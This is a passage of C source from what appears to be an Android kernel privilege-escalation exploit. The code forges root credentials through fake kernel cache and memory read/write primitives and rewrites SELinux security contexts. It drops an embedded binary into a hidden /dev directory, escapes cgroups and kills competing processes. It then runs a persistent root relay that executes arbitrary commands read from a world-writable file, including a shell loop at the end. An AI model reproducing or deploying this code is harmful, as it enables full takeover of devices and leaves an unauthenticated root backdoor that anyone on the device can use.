            pshm->gid0_gr = gr;
            pshm->gid0_stage = 1;
            pshm->gid0_uid = (uint32_t)getuid();
            pshm->gid0_gid = (uint32_t)getgid();
          }
          /* The setresgid commit already replaced the fobj cred with a fresh
           * slab object, and this (init) domain cannot run the ashmem ioctl
           * that the configfs primitive needs.  So the parent arms the fake
           * cred_jar cache for us and we only issue the two commits:
           *   r1 -> cred becomes fobj (parent then writes fobj->security)
           *   r2 -> live cred gets the inherited (shell) SELinux blob        */
          int rs = 0;
          if (pshm) {
            /* tight poll: the fake-jar window is open from the parent's
             * arm until r1_done+restore; every ms here is exposure. */
            for (int t = 0; t < 100000 && !pshm->gid_r1; t++) {
              usleep(100);
            }
            if (pshm->gid_r1) {
              errno = 0;
              long r1 = syscall(SYS_setresuid, 0, 0, 0);
              if (r1 == 0) {
                pshm->gid_r1_done = 1;
                /* Between r1 and r2 this task's cred IS fobj, so
                 * cred->security == fobj->security == the page-backed tsec
                 * the parent can rewrite.  Wait for the parent's r2 signal. */
                for (int t = 0; t < 60000 && !pshm->gid_r2; t++)
                  usleep(50);
                if (pshm->gid_r2) {
                  /* Second commit: allocate a REAL cred from the restored
                   * cred_jar.  prepare_creds() copies fobj (whose security now
                   * points at our tsec template) into a genuine slab cred with
                   * a genuine SELinux blob, so the live task no longer keeps a
                   * page-backed cred/security.  put_cred(fobj) is harmless
                   * because fobj->usage is pinned by the parent. */
                  errno = 0;
                  long r2 = syscall(SYS_setresuid, 0, 0, 0);
                  rs = (r2 == 0);
                  pshm->gid_r2_done = 1;
                }
              } else {
                pshm->gid_r1_done = 1;
                pshm->gid_r2_done = 1;
              }
            }
          }
          if (pshm) {
            pshm->gid0_rs = rs;
            pshm->gid0_stage = 2;
            pshm->gid0_uid = (uint32_t)getuid();
            pshm->gid0_gid = (uint32_t)getgid();
          }
          gid0_dbg("worker gid0 setresgid=%d(%d) setgroups=%d(%d) recommit=%d "
                   "uid=%u gid=%u\n",
                   sg, sge, gr, gre, rs, getuid(), getgid());
          pr_info("rootsvc: worker credentials committed sg=%d(%d) gr=%d(%d) "
                  "recommit=%d uid=%u gid=%u\n",
                  sg, sge, gr, gre, rs, getuid(), getgid());
          fsync(1);
          /* Terminate any stale worker processes from previous runs */
          DIR *pd = opendir("/proc");
          if (pd) {
            struct dirent *de;
            while ((de = readdir(pd)) != NULL) {
              if (de->d_name[0] >= '0' && de->d_name[0] <= '9') {
                pid_t p = (pid_t)atoi(de->d_name);
                if (p > 1 && p != getpid() && p != getppid()) {
                  char cmdline[128];
                  snprintf(cmdline, sizeof(cmdline), "/proc/%d/cmdline", p);
                  int cf = open(cmdline, O_RDONLY);
                  if (cf >= 0) {
                    char cb[128];
                    ssize_t cr = read(cf, cb, sizeof(cb) - 1);
                    close(cf);
                    if (cr > 0) {
                      cb[cr] = 0;
                      if (strstr(cb, "sleep 3") || strstr(cb, "cve-exp64")) {
                        kill(p, SIGKILL);
                      }
                    }
                  }
                }
              }
            }
            closedir(pd);
          }
        }
        errno = 0;
        /* In init-domain mode the worker must NOT fork the relay: copy_creds()
         * on a normal fork runs prepare_creds(), which kzalloc's a fresh
         * security blob and copies our tsec *content* -- the child's
         * cred->security is then a real blob we can no longer rewrite, so its
         * sid would be frozen.  Serving directly from the worker keeps
         * cred->security == tsec (page-backed, sid rewritable). */
        const char *fi_r = getenv("SVC_FINAL_INIT");
        int init_mode_r = fi_r && strcmp(fi_r, "0") != 0;
        pid_t rl = init_mode_r ? 0 : fork();
        if (!init_mode_r) {
          pr_info("rootsvc: relay fork ret=%d errno=%d\n", (int)rl, errno);
        }
        fsync(1);
        if (rl == 0) {
          /* Detach from the exploit's controlling terminal: when the adb
           * shell exits, the pty master closes and the kernel sends SIGHUP
           * to the foreground pgrp, which used to kill the service. */
          setsid();
          signal(SIGHUP, SIG_IGN);
          signal(SIGPIPE, SIG_IGN);
          pshm->relay_ready = 1;
          pr_info("rootsvc: relay child up uid=%u gid=%u\n", getuid(), getgid());
          fsync(1);
          const char *svc_fi = getenv("SVC_FINAL_INIT");
          int no_file_chan = svc_fi && strcmp(svc_fi, "0") != 0;
          extern const unsigned char embedded_hu_start[];
          extern const unsigned char embedded_hu_end[];
          size_t hu_sz = (size_t)(embedded_hu_end - embedded_hu_start);
          /* In SVC_FINAL_INIT=0 the relay runs in the inherited shell domain
           * while hvc3 (which makes the policy permissive) is only installed
           * by the parent AFTER this fork.  mkdir/open on /dev is denied until
           * then, so retry for a few seconds instead of silently leaving hu
           * undeployed (that made FINAL_INIT=0 look like a hang). */
          int hu_ok = (hu_sz == 0);
          int cg_ok = 0;
          for (int attempt = 0; attempt < 50; attempt++) {
            if (!cg_ok) {
              cg_ok = cgroup_escape_self();
            }
            if (!hu_ok) {
              mkdir("/dev/.hagisk_dev", 0777);
              chmod("/dev/.hagisk_dev", 0777);
              int hfd = open("/dev/.hagisk_dev/hu",
                             O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
              if (hfd >= 0) {
                size_t hoff = 0;
                while (hoff < hu_sz) {
                  ssize_t hw =
                      write(hfd, embedded_hu_start + hoff, hu_sz - hoff);
                  if (hw <= 0) break;
                  hoff += (size_t)hw;
                }
                fchmod(hfd, 0755);
                close(hfd);
                struct stat st;
                if (stat("/dev/.hagisk_dev/hu", &st) == 0 &&
                    st.st_size == (off_t)hu_sz) {
                  hu_ok = 1;
                }
              }
            }
            if (hu_ok && cg_ok)
              break;
            usleep(100000);
          }
          pr_info("rootsvc: hu deploy ok=%d size=%zu cgroup_root=%d\n", hu_ok,
                  hu_sz, cg_ok);
          if (!no_file_chan) {
            int mk = open("/dev/.hagisk_dev/su.cmd",
                          O_WRONLY | O_CREAT, 0666);
            if (mk >= 0) {
              fchmod(mk, 0666);
              close(mk);
            }
          }
          uint32_t seen = 0;
          uint32_t bdone = 0;
          uint32_t rdone = 0;
          int bfd = -1;
          struct relay_tty rt = { -1, -1, -1, 0, 0, 0, 0, 0 };
          if (no_file_chan) {
            /* Touch /system/bin/sh once: erofs defers the security xattr until
             * the inode is first resolved, and only then does the kernel insert
             * u:object_r:shell_exec:s0 into the sidtab.  Without this the SID
             * scan below cannot see it. */
            int sf = open("/system/bin/sh", O_RDONLY);
            if (sf >= 0) {
              close(sf);
            }
          }
          /* Detach relay from terminal stdio to prevent inherited fd leaks */
          int nd = open("/dev/null", O_RDWR);
          if (nd >= 0) {
            dup2(nd, 0);
            dup2(nd, 1);
            dup2(nd, 2);
            if (nd > 2) close(nd);
          }
          int srv_sock = hu_sock_init();
          for (;;) {
            while (waitpid(-1, NULL, WNOHANG) > 0) {}
            hu_sock_pump(srv_sock);
            tty_pump(&rt);
            relay_blob_service((struct relay_blob_shm *)&pshm->blob_req,
                               &bdone, &bfd);
            relay_run_service((struct relay_blob_shm *)&pshm->blob_req,
                              &rdone);
            /* no_file_chan mode: the socket IS the channel; opening the
             * shell_data_file every 20 ms once perm_ok=1 was 50 f2fs walks/s
             * of pure background load (relay stime 26 s, ~7% of a core). */
            int cf_fd = no_file_chan ? -1
                                    : open("/dev/.hagisk_dev/su.cmd", O_RDONLY);
            if (cf_fd >= 0) {
              char buf[4096];
              ssize_t rn = read(cf_fd, buf, sizeof(buf) - 1);
              close(cf_fd);
              if (rn > 0) {
                buf[rn] = 0;
                uint32_t total = 0;
                for (ssize_t i = 0; i < rn; i++) {
                  if (buf[i] == '\n') {
                    total++;
                  }
                }
                if (total > seen) {
                  uint32_t idx = 0;
                  ssize_t start = 0;
                  for (ssize_t i = 0; i <= rn; i++) {
                    if (i == rn || buf[i] == '\n') {
                      idx++;
                      if (idx > seen) {
                        ssize_t ln = i - start;
                        if (ln > 500) {
                          ln = 500;
                        }
                        if (ln > 0) {
                          memcpy((void *)pshm->cmd, buf + start, ln);
                          pshm->cmd[ln] = 0;
                          pshm->out_len = 0;
                          pshm->exit_status = -1;
                          pshm->cmd_seq++;
                          uint32_t want = pshm->cmd_seq;
                          for (int t = 0; t < 12000; t++) {
                            if (pshm->out_done == want) {
                              break;
                            }
                            /* keep servicing file-bridge requests: the worker
                             * may block waiting for a chunk while we wait for
                             * this command's output. */
                            relay_blob_service(
                                (struct relay_blob_shm *)&pshm->blob_req,
                                &bdone, &bfd);
                            relay_run_service(
                                (struct relay_blob_shm *)&pshm->blob_req,
                                &rdone);
                            usleep(2000);
                          }
                          int ofd = open("/dev/.hagisk_dev/su.out",
                                         O_WRONLY | O_CREAT | O_APPEND, 0666);
                          if (ofd >= 0) {
                            char hdr[600];
                            int hn = snprintf(hdr, sizeof(hdr), "## %s\n",
                                              (char *)pshm->cmd);
                            if (hn > 0) {
                              ssize_t w1 = write(ofd, hdr, hn);
                              (void)w1;
                            }
                            if (pshm->out_len) {
                              ssize_t w2 = write(ofd, (const void *)pshm->out,
                                                 pshm->out_len);
                              (void)w2;
                            }
                            char ftr[64];
                            int fn = snprintf(ftr, sizeof(ftr), "## rc=%d\n",
                                              (int)pshm->exit_status);
                            if (fn > 0) {
                              ssize_t w3 = write(ofd, ftr, fn);
                              (void)w3;
                            }
                            close(ofd);
                          }
                        }
                      }
                      start = i + 1;
                    }
                  }
                  seen = total;
                }
              }
            }
            if (no_file_chan && !rt.active && srv_sock >= 0) {
              struct pollfd pfd = { .fd = srv_sock, .events = POLLIN, .revents = 0 };
              poll(&pfd, 1, 500);
            } else {
              usleep(20000);
            }
          }
        }
        /* worker: wait until the parent has installed the final SID,
         * then serve commands. */
        while (!pshm->svc_go)
          usleep(1000);
        pr_info("rootsvc: worker live sid_go uid=%u euid=%u\n", getuid(),
                geteuid());
        fsync(1);
        uint32_t lastc = 0;
        for (;;) {
          if (pshm->cmd_seq != lastc) {
            lastc = pshm->cmd_seq;
            char cmd[512];
            memset(cmd, 0, sizeof(cmd));
            for (int ci = 0; ci < 511; ci++) {
              cmd[ci] = pshm->cmd[ci];
            }
            int native_done = 0;
            /* Shell metacharacters must go to /system/bin/sh -c; the native
             * fast paths only handle a plain "verb arg" line. */
            int plain = strpbrk(cmd, "|&;<>") == NULL;
            if (plain && strncmp(cmd, "ls", 2) == 0 &&
                (cmd[2] == 0 || cmd[2] == ' ')) {
              char *p = cmd + 2;
              int long_fmt = 0;
              int show_all = 0;
              int dir_only = 0;
              char *arg = "/";
              while (*p) {
                while (*p == ' ') p++;
                if (!*p) break;
                if (*p == '-') {
                  p++;
                  while (*p && *p != ' ') {
                    if (*p == 'l') long_fmt = 1;
                    if (*p == 'a') show_all = 1;
                    if (*p == 'd') dir_only = 1;
                    p++;
                  }
                } else {
                  arg = p;
                  while (*p && *p != ' ') p++;
                  if (*p) *p++ = 0;
                  break;
                }
              }
              uint32_t total = 0;
              char *wild = strpbrk(arg, "*?");
              char dir_path[256];
              char pat[128];
              const char *match_pat = NULL;
              if (wild) {
                char *slash = strrchr(arg, '/');
                if (slash) {
                  size_t dlen = (size_t)(slash - arg);
                  if (dlen == 0) dlen = 1;
                  if (dlen >= sizeof(dir_path)) dlen = sizeof(dir_path) - 1;
                  strncpy(dir_path, arg, dlen);
                  dir_path[dlen] = 0;
                  strncpy(pat, slash + 1, sizeof(pat) - 1);
                  pat[sizeof(pat) - 1] = 0;
                } else {
                  strcpy(dir_path, ".");
                  strncpy(pat, arg, sizeof(pat) - 1);
                  pat[sizeof(pat) - 1] = 0;
                }
                match_pat = pat;
                arg = dir_path;
              }

              struct stat direct_st;
              if (!wild && !dir_only && stat(arg, &direct_st) == 0 && !S_ISDIR(direct_st.st_mode)) {
                char line[512];
                char type_c = S_ISLNK(direct_st.st_mode) ? 'l' : '-';
                int ll = 0;
                if (long_fmt) {
                  ll = snprintf(line, sizeof(line), "%c%04o %4u %4u %8llu %s\n",
                                type_c, direct_st.st_mode & 0777,
                                (unsigned)direct_st.st_uid, (unsigned)direct_st.st_gid,
                                (unsigned long long)direct_st.st_size, arg);
                } else {
                  ll = snprintf(line, sizeof(line), "%s\n", arg);
                }
                if (ll > 0 && ll < 2000) {
                  memcpy((void *)pshm->out, line, (size_t)ll);
                  total = (uint32_t)ll;
                }
                pshm->exit_status = 0;
                pshm->out_len = total;
                pshm->out_done = lastc;
                native_done = 1;
                continue;
              }

              if (dir_only) {
                struct stat st;
                if (stat(arg, &st) == 0) {
                  char m[256];
                  int ml = snprintf(m, sizeof(m), "%c%04o %u %u %llu %s\n",
                                    S_ISDIR(st.st_mode) ? 'd' : '-',
                                    st.st_mode & 0777,
                                    (unsigned)st.st_uid,
                                    (unsigned)st.st_gid,
                                    (unsigned long long)st.st_size, arg);
                  if (ml > 0 && ml < 2000) {
                    memcpy((void *)pshm->out, m, (size_t)ml);
                    total = (uint32_t)ml;
                  }
                  pshm->exit_status = 0;
                } else {
                  const char *m = "ls: stat failed\n";
                  uint32_t ml = (uint32_t)strlen(m);
                  memcpy((void *)pshm->out, m, ml);
                  total = ml;
                  pshm->exit_status = 1;
                }
              } else {
                DIR *dp = NULL;
                for (int att = 0; att < 10; att++) {
                  dp = opendir(arg);
                  if (dp) break;
                  if (errno != EACCES && errno != EPERM) break;
                  usleep(60000); /* the AVC patcher grants it, then retry */
                }
                if (!dp) {
                  char m[256];
                  int ml = snprintf(m, sizeof(m), "ls: opendir failed on %s\n", arg);
                  if (ml > 0 && ml < 2000) {
                    memcpy((void *)pshm->out, m, (size_t)ml);
                    total = (uint32_t)ml;
                  }
                  pshm->exit_status = 1;
                } else {
                  int dfd = dirfd(dp);
                  struct dirent *de;
                  while ((de = readdir(dp)) != NULL) {
                    if (match_pat) {
                      if (fnmatch(match_pat, de->d_name, 0) != 0) {
                        continue;
                      }
                    } else if (!show_all && de->d_name[0] == '.') {
                      continue;
                    }
                    if (long_fmt && dfd >= 0) {
                      struct stat st;
                      if (fstatat(dfd, de->d_name, &st, AT_SYMLINK_NOFOLLOW) == 0) {
                        char line[512];
                        char type_c = S_ISDIR(st.st_mode) ? 'd' : (S_ISLNK(st.st_mode) ? 'l' : '-');
                        int ll = snprintf(line, sizeof(line), "%c%04o %4u %4u %8llu %s\n",
                                          type_c, st.st_mode & 0777,
                                          (unsigned)st.st_uid, (unsigned)st.st_gid,
                                          (unsigned long long)st.st_size, de->d_name);
                        if (ll > 0 && total + (size_t)ll < 2000) {
                          memcpy((void *)((char *)pshm->out + total), line, (size_t)ll);
                          total += (uint32_t)ll;
                          continue;
                        }
                      }
                    }
                    uint32_t nl = (uint32_t)strlen(de->d_name);
                    if (total + nl + 1 >= 2000) {
                      break;
                    }
                    memcpy((void *)((char *)pshm->out + total), de->d_name, nl);
                    total += nl;
                    ((char *)pshm->out)[total++] = '\n';
                  }
                  closedir(dp);
                  pshm->exit_status = 0;
                }
              }
              pshm->out_len = total;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (plain && (strcmp(cmd, "dmesg") == 0 || strncmp(cmd, "dmesg ", 6) == 0)) {
              extern int klogctl(int type, char *bufp, int len);
              int r = klogctl(3, (char *)pshm->out, 1999);
              if (r < 0) {
                char m[128];
                int ml = snprintf(m, sizeof(m), "dmesg: klogctl failed: %s\n", strerror(errno));
                if (ml > 0 && ml < 2000) {
                  memcpy((void *)pshm->out, m, (size_t)ml);
                  pshm->out_len = (uint32_t)ml;
                }
                pshm->exit_status = 1;
              } else {
                pshm->out_len = (uint32_t)r;
                pshm->exit_status = 0;
              }
              pshm->out_done = lastc;
              native_done = 1;
            } else if (plain && strncmp(cmd, "cat ", 4) == 0) {
              char *arg = cmd + 4;
              while (*arg == ' ') {
                arg++;
              }
              int fd2 = -1;
              for (int att = 0; att < 10; att++) {
                fd2 = open(arg, O_RDONLY);
                if (fd2 >= 0) {
                  break;
                }
                if (errno != EACCES && errno != EPERM) {
                  break;
                }
                usleep(60000);   /* the AVC patcher grants it, then retry */
              }
              uint32_t total = 0;
              if (fd2 < 0) {
                char m[256];
                int ml = snprintf(m, sizeof(m), "cat: %s: open failed\n", arg);
                if (ml > 0) {
                  if (ml > 2000) {
                    ml = 2000;
                  }
                  memcpy((void *)pshm->out, m, ml);
                  total = (uint32_t)ml;
                }
                pshm->exit_status = 1;
              } else {
                ssize_t rr = read(fd2, (void *)pshm->out, 2000);
                total = (rr > 0) ? (uint32_t)rr : 0;
                pshm->exit_status = (rr < 0) ? 1 : 0;
                close(fd2);
              }
              pshm->out_len = total;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (plain && strncmp(cmd, "rm ", 3) == 0) {
              char *arg = cmd + 3;
              while (*arg == ' ') arg++;
              while (*arg == '-') {
                arg++;
                while (*arg && *arg != ' ') arg++;
                while (*arg == ' ') arg++;
              }
              char m[256];
              int ml = 0;
              if (unlink(arg) == 0) {
                ml = snprintf(m, sizeof(m), "rm: %s removed\n", arg);
                pshm->exit_status = 0;
              } else {
                ml = snprintf(m, sizeof(m), "rm: %s failed: %s\n", arg, strerror(errno));
                pshm->exit_status = 1;
              }
              if (ml > 2000) ml = 2000;
              memcpy((void *)pshm->out, m, (size_t)ml);
              pshm->out_len = (uint32_t)ml;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (plain && strncmp(cmd, "dd ", 3) == 0) {
              /* native dd: if=/of=/bs=/count= with per-open retry so the first
               * access to a fresh AVC tuple still succeeds after the patcher
               * grants it. */
              char *ifs = NULL, *ofs = NULL, *bss = NULL, *cnts = NULL;
              char *sp = cmd + 3;
              while (*sp) {
                while (*sp == ' ') {
                  sp++;
                }
                if (!*sp) {
                  break;
                }
                char *tok = sp;
                while (*sp && *sp != ' ') {
                  sp++;
                }
                if (*sp) {
                  *sp++ = 0;
                }
                if (strncmp(tok, "if=", 3) == 0) {
                  ifs = tok + 3;
                } else if (strncmp(tok, "of=", 3) == 0) {
                  ofs = tok + 3;
                } else if (strncmp(tok, "bs=", 3) == 0) {
                  bss = tok + 3;
                } else if (strncmp(tok, "count=", 6) == 0) {
                  cnts = tok + 6;
                }
              }
              static unsigned char ddbuf[65536];
              size_t bs = bss ? (size_t)strtoul(bss, NULL, 0) : sizeof(ddbuf);
              if (bs == 0 || bs > sizeof(ddbuf)) {
                bs = sizeof(ddbuf);
              }
              unsigned long long limit =
                  cnts ? strtoull(cnts, NULL, 0) : 0;
              int sfd = -1, dfd = -1;
              for (int att = 0; att < 12 && ifs; att++) {
                sfd = open(ifs, O_RDONLY);
                if (sfd >= 0) {
                  break;
                }
                if (errno != EACCES && errno != EPERM) {
                  break;
                }
                usleep(60000);
              }
              for (int att = 0; att < 12 && ofs; att++) {
                dfd = open(ofs, O_WRONLY | O_CREAT | O_TRUNC, 0644);
                if (dfd >= 0) {
                  break;
                }
                if (errno != EACCES && errno != EPERM) {
                  break;
                }
                usleep(60000);
              }
              unsigned long long done = 0;
              int derr = 0;
              int dst_errno = (dfd < 0) ? errno : 0;
              int bridge = 0;
              if (!ifs || !ofs) {
                derr = EINVAL;
              } else if (sfd < 0) {
                derr = errno;
              } else if (dfd < 0) {
                if (dst_errno == EACCES || dst_errno == EPERM) {
                  bridge = 1;   /* dest label writable only by the relay */
                } else {
                  derr = dst_errno;
                }
              }
              if (bridge) {
                /* Stream through the shell-SID relay: worker reads the source
                 * (e.g. a raw block device it alone may open) and hands chunks
                 * to the relay, which writes the destination file. */
                uint32_t req = pshm->blob_req;
                memset((void *)pshm->blob_name, 0, 128);
                for (int i = 0; i < 127 && ofs[i]; i++) {
                  pshm->blob_name[i] = ofs[i];
                }
                pshm->blob_off = 0xffffffffu;
                pshm->blob_len = 0;
                pshm->blob_req = ++req;
                int ok = 0;
                for (int t = 0; t < 3000; t++) {
                  if (pshm->blob_done == req) {
                    ok = 1;
                    break;
                  }
                  usleep(1000);
                }
                if (!ok) {
                  derr = ETIMEDOUT;
                } else if (pshm->blob_err) {
                  derr = pshm->blob_err;
                }
                unsigned long long off = 0;
                while (!derr) {
                  ssize_t rn = read(sfd, ddbuf, bs);
                  if (rn < 0) {
                    derr = errno;
                    break;
                  }
                  if (rn == 0) {
                    break;
                  }
                  ssize_t pos = 0;
                  while (pos < rn && !derr) {
                    uint32_t chunk = (uint32_t)(rn - pos);
                    if (chunk > sizeof(pshm->blob_data)) {
                      chunk = sizeof(pshm->blob_data);
                    }
                    memcpy((void *)pshm->blob_data, ddbuf + pos, chunk);
                    pshm->blob_off = (uint32_t)off;
                    pshm->blob_len = chunk;
                    pshm->blob_req = ++req;
                    ok = 0;
                    for (int t = 0; t < 3000; t++) {
                      if (pshm->blob_done == req) {
                        ok = 1;
                        break;
                      }
                      usleep(1000);
                    }
                    if (!ok) {
                      derr = ETIMEDOUT;
                      break;
                    }
                    if (pshm->blob_err) {
                      derr = pshm->blob_err;
                      break;
                    }
                    off += chunk;
                    pos += chunk;
                    if (limit && off >= limit * (unsigned long long)bs) {
                      break;
                    }
                  }
                  done = off;
                  if (limit && off >= limit * (unsigned long long)bs) {
                    break;
                  }
                }
                pshm->blob_off = 0xfffffffdU;
                pshm->blob_len = 0;
                pshm->blob_req = ++req;
                for (int t = 0; t < 3000; t++) {
                  if (pshm->blob_done == req) {
                    break;
                  }
                  usleep(1000);
                }
              } else if (!derr) {
                for (;;) {
                  ssize_t rn = read(sfd, ddbuf, bs);
                  if (rn < 0) {
                    derr = errno;
                    break;
                  }
                  if (rn == 0) {
                    break;
                  }
                  ssize_t off = 0;
                  while (off < rn) {
                    ssize_t wn = write(dfd, ddbuf + off, (size_t)(rn - off));
                    if (wn <= 0) {
                      derr = errno;
                      break;
                    }
                    off += wn;
                  }
                  if (derr) {
                    break;
                  }
                  done += (unsigned long long)rn;
                  if (limit && done >= limit * (unsigned long long)bs) {
                    break;
                  }
                }
              }
              if (sfd >= 0) {
                close(sfd);
              }
              if (dfd >= 0) {
                close(dfd);
              }
              char m[160];
              int ml = derr
                           ? snprintf(m, sizeof(m), "dd: error %d after %llu\n",
                                      derr, done)
                           : snprintf(m, sizeof(m), "dd: %llu bytes\n", done);
              if (ml > 0) {
                if (ml > 2000) {
                  ml = 2000;
                }
                memcpy((void *)pshm->out, m, (size_t)ml);
              }
              pshm->out_len = (ml > 0) ? (uint32_t)ml : 0;
              pshm->exit_status = derr ? 1 : 0;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (strncmp(cmd, "klog", 4) == 0 &&
                       (cmd[4] == 0 || cmd[4] == ' ')) {
              /* Tail of the kernel ring buffer; only the init domain holds
               * CAP_SYSLOG, so this is the one way to see HKIP oopses.
               * Prefer the last BUG/oops block over the very tail. */
              static char kb[1 << 20];
              int n = (int)syscall(116 /* SYS_syslog */, 3, kb,
                                   (int)sizeof(kb));
              const char *src = kb;
              int len = n;
              if (n > 0) {
                const char *keys[] = {"kernel BUG at", "Internal error",
                                      "Unable to handle", "hkip_set_bit",
                                      "HKIP", "BUG:"};
                const char *best = NULL;
                for (unsigned k = 0;
                     k < sizeof(keys) / sizeof(keys[0]) && !best; k++) {
                  const char *p = kb;
                  int kl = (int)strlen(keys[k]);
                  while ((p = strstr(p, keys[k])) != NULL) {
                    best = p;
                    p += kl;
                  }
                }
                if (best) {
                  int shift = -400;
                  if (cmd[4] == ' ') {
                    shift = (int)strtol(cmd + 5, NULL, 0);
                  }
                  src = best + shift;
                  if (src < kb) {
                    src = kb;
                  }
                  if (src > kb + n) {
                    src = kb + n;
                  }
                  len = (int)(kb + n - src);
                  if (len > 1900) {
                    len = 1900;
                  }
                } else if (n > 1900) {
                  src = kb + n - 1900;
                  len = 1900;
                }
              }
              if (n <= 0) {
                src = "klog: denied\n";
                len = (int)strlen(src);
              }
              if (len > 1900) {
                len = 1900;
              }
              memcpy((void *)pshm->out, src, (size_t)len);
              pshm->out_len = (uint32_t)len;
              pshm->exit_status = (n > 0) ? 0 : 1;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (strcmp(cmd, "id") == 0) {
              char m[128];
              int ml = snprintf(m, sizeof(m), "uid=%u gid=%u euid=%u egid=%u\n",
                                getuid(), getgid(), geteuid(), getegid());
              if (ml > 0) {
                if (ml > 2000) {
                  ml = 2000;
                }
                memcpy((void *)pshm->out, m, ml);
              }
              pshm->out_len = (ml > 0) ? (uint32_t)ml : 0;
              pshm->exit_status = 0;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (strcmp(cmd, "attr") == 0 ||
                       strcmp(cmd, "ctx") == 0) {
              char m[128];
              int ml = snprintf(m, sizeof(m), "uid=%u euid=%u gid=%u attr=",
                                getuid(), geteuid(), getgid());
              int fd2 = open("/proc/self/attr/current", O_RDONLY);
              if (fd2 >= 0 && ml > 0 && ml < 100) {
                ssize_t rr = read(fd2, m + ml, sizeof(m) - (size_t)ml - 1);
                if (rr > 0) {
                  ml += (int)rr;
                  m[ml] = 0;
                }
                close(fd2);
              } else {
                ml = snprintf(m, sizeof(m), "attr: open failed\n");
              }
              if (ml > 2000) {
                ml = 2000;
              }
              memcpy((void *)pshm->out, m, (size_t)ml);
              pshm->out_len = (uint32_t)ml;
              pshm->exit_status = 0;
              pshm->out_done = lastc;
              native_done = 1;
            }
            if (native_done) {
              continue;
            }
            /* Arbitrary shell lines run in the relay (uid 0, shell domain):
             * the init worker itself may not exec /system/bin/sh. */
            {
              uint32_t req = pshm->run_req;
              for (int i = 0; i < 511; i++) {
                pshm->run_cmd[i] = cmd[i];
              }
              pshm->run_cmd[511] = 0;
              pshm->run_len = 0;
              pshm->run_rc = 127;
              pshm->run_req = ++req;
              int ok = 0;
              for (int t = 0; t < 6000; t++) {
                if (pshm->run_done == req) {
                  ok = 1;
                  break;
                }
                usleep(5000);
              }
              uint32_t total = 0;
              if (ok) {
                total = pshm->run_len;
                if (total > 2000) {
                  total = 2000;
                }
                if (total) {
                  memcpy((void *)pshm->out, (const void *)pshm->run_out,
                         total);
                }
                pshm->exit_status = pshm->run_rc;
              } else {
                pshm->exit_status = 124;   /* timeout */
              }
              pshm->out_len = total;
              pshm->out_done = lastc;
            }
          } else {
            usleep(5000);
          }
        }
      }
      if (pg[0] >= 0) {
        ssize_t gr = read(pg[0], &go, 1);
        (void)gr;
        close(pg[0]);
      }
      pr_info("fk3: worker awake go=%c uid=%u euid=%u\n", go, getuid(),
              geteuid());
      fsync(1);
      if (go == 'G') {
        /* execve keeps the same task/pid, so the HKIP bit enrolled by the
         * unshare commit survives; no fork -> no hkip_init_task HVC for a
         * foreign pid.  The proof command uses shell builtins only (read /
         * case / echo + redirection), so it needs no fork either. */
        execl("/system/bin/sh", "sh", "-c",
              "mkdir -p /dev/.hagisk_dev; chmod 777 /dev/.hagisk_dev; "
              "echo START > /dev/.hagisk_dev/ROOT_SUCCESS; "
              "while read -r k v; do case \"$k\" in "
              "Uid:) echo \"UID=$v\" >> /dev/.hagisk_dev/ROOT_SUCCESS;; "
              "Gid:) echo \"GID=$v\" >> /dev/.hagisk_dev/ROOT_SUCCESS;; "
              "esac; done < /proc/self/status; "
              "cd /data 2>/dev/null && echo CD_DATA_OK "
              ">> /dev/.hagisk_dev/ROOT_SUCCESS; "
              "/system/bin/id > /dev/.hagisk_dev/fork_id.txt 2>&1; "
              "echo FORK_RC=$? >> /dev/.hagisk_dev/ROOT_SUCCESS; "
              "echo END >> /dev/.hagisk_dev/ROOT_SUCCESS; "
              ": > /dev/.hagisk_dev/su.out; chmod 666 /dev/.hagisk_dev/su.out; "
              ": > /dev/.hagisk_dev/su.cmd; chmod 666 /dev/.hagisk_dev/su.cmd; "
              "seen=0; while true; do "
              "n=$(wc -l < /dev/.hagisk_dev/su.cmd 2>/dev/null); "
              "[ -z \"$n\" ] && n=0; "
              "if [ \"$n\" -gt \"$seen\" ]; then "
              "sed -n \"$((seen+1)),${n}p\" /dev/.hagisk_dev/su.cmd "
              "> /dev/.hagisk_dev/su.pending; "
              "while IFS= read -r c; do "
              "echo \"## $c\" >> /dev/.hagisk_dev/su.out; "
              "/system/bin/sh -c \"$c\" >> /dev/.hagisk_dev/su.out 2>&1; "
              "echo \"## rc=$?\" >> /dev/.hagisk_dev/su.out; "
              "done < /dev/.hagisk_dev/su.pending; seen=$n; fi; sleep 1; done",
              (char *)NULL);
        pr_info("fk3: exec errno=%d\n", errno);
        fsync(1);
      }
      for (;;) {
        pause();
      }
    }

    if (pw[1] >= 0) {
      close(pw[1]);
    }
    if (pg[0] >= 0) {
      close(pg[0]);
    }
    struct fk3_ready rr;
    memset(&rr, 0, sizeof(rr));
    ssize_t rr_ret = -1;
    if (pw[0] >= 0) {
      rr_ret = read(pw[0], &rr, sizeof(rr));
      close(pw[0]);
    }
    pr_info("fk3: parent_fork=%d(%d) ready=%zd pid=%d unshare=%d(%d)\n",
            (int)w, fork_errno, rr_ret, (int)rr.pid, (int)rr.ur_ret,
            (int)rr.ur_errno);

    int patched = 0;
    uint64_t readback_uid = 0xdeadbeef;
    uint64_t orig_sec = 0;
    uintptr_t fobj_p = page_base + 0x2200;
    if (rr_ret == (ssize_t)sizeof(rr) && rr.pid > 0) {
      uint64_t real_jar = 0;
      configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar,
                         sizeof(real_jar));
      uintptr_t fobj = fobj_p;
      configfs_read_once(fd, fobj + CRED_SECURITY_OFF, &orig_sec, sizeof(orig_sec));
      /* The worker has to reach gid 0 through setresgid(), which
       * requires the inherited (shell) security blob again afterwards.  Stash
       * the pre-SVC_SID pointer in our page so the worker can restore it. */
      if (orig_sec && (orig_sec >> 48) == 0xffffULL) {
        configfs_write_once(fd, page_base + 0x2600, &orig_sec,
                            sizeof(orig_sec));
        pr_info("gid0: stashed original security=%016llx\n",
                (unsigned long long)orig_sec);
      }
      uint64_t hdr[3] = {0, 0, 0};
      configfs_read_once(fd, fobj, hdr, sizeof(hdr));
      pr_info("fk3: fobj usage=%u uid=%u uid2=%u\n", (unsigned)hdr[0],
              (unsigned)(hdr[0] >> 32), (unsigned)hdr[1]);
      uint64_t caps = 0x000001ffffffffffULL;
